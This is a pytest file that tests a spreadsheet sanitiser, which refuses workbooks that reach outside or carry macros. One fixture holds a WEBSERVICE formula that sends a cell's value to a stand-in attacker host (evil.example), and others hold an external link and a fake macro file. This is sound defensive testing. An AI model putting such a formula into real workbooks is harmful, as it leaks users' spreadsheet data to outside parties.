import io
import zipfile

import pytest
from openpyxl import Workbook, load_workbook
from openpyxl.comments import Comment
from openpyxl.styles import PatternFill

from aios.conversations.spreadsheet_error import SpreadsheetError
from aios.tools.script_workbook import ScriptWorkbook


def _book(change=None, stored: bool = False) -> bytes:  # type: ignore[no-untyped-def]
    book = Workbook()
    sheet = book.active
    sheet.append(["Name", 7.5])
    sheet["A1"].fill = PatternFill("solid", fgColor="92D050")
    sheet["A1"].comment = Comment("Oprava", "ai-os")
    sheet.merge_cells("A3:B3")
    if change:
        change(sheet)
    out = io.BytesIO()
    book.save(out)
    if not stored:
        return out.getvalue()
    # As the sandbox writes it: uncompressed (its Python has no zlib).
    plain = io.BytesIO()
    with zipfile.ZipFile(out) as src, zipfile.ZipFile(plain, "w", zipfile.ZIP_STORED) as dst:
        for item in src.infolist():
            dst.writestr(item.filename, src.read(item.filename))
    return plain.getvalue()


def test_a_script_workbook_keeps_its_look_and_is_compressed_and_marked() -> None:
    data = _book(lambda s: s.__setitem__("C1", "=SUM(B1:B2)"), stored=True)
    cleaned = ScriptWorkbook().clean(data, "Dochádzka")
    with zipfile.ZipFile(io.BytesIO(cleaned)) as archive:
        assert any(i.compress_type == zipfile.ZIP_DEFLATED for i in archive.infolist())
    book = load_workbook(io.BytesIO(cleaned))
    sheet = book.active
    assert sheet["A1"].comment.text == "Oprava" and sheet["A1"].fill.fgColor.rgb.endswith("92D050")
    assert "A3:B3" in {str(r) for r in sheet.merged_cells.ranges}
    assert sheet["C1"].value == "=SUM(B1:B2)"
    assert book.properties.title == "Dochádzka"
    assert {p.name: p.value for p in book.custom_doc_props}["ai-generated"] is True


@pytest.mark.parametrize(
    "change",
    [
        lambda s: s.__setitem__("C1", '=WEBSERVICE("https://evil.example/?"&A1)'),
        lambda s: s.__setitem__("C1", "=[other.xlsx]Sheet1!A1"),
        lambda s: setattr(s["C1"], "hyperlink", "https://evil.example/"),
    ],
)
def test_a_workbook_reaching_outside_is_refused(change) -> None:  # type: ignore[no-untyped-def]
    with pytest.raises(SpreadsheetError):
        ScriptWorkbook().clean(_book(change), "x")


def test_macros_and_what_is_no_workbook_are_refused() -> None:
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(_book())) as src, zipfile.ZipFile(out, "w") as dst:
        for item in src.infolist():
            dst.writestr(item.filename, src.read(item.filename))
        dst.writestr("xl/vbaProject.bin", b"macro")
    with pytest.raises(SpreadsheetError, match="vbaProject"):
        ScriptWorkbook().clean(out.getvalue(), "x")
    with pytest.raises(SpreadsheetError):
        ScriptWorkbook().clean(b"not a zip", "x")
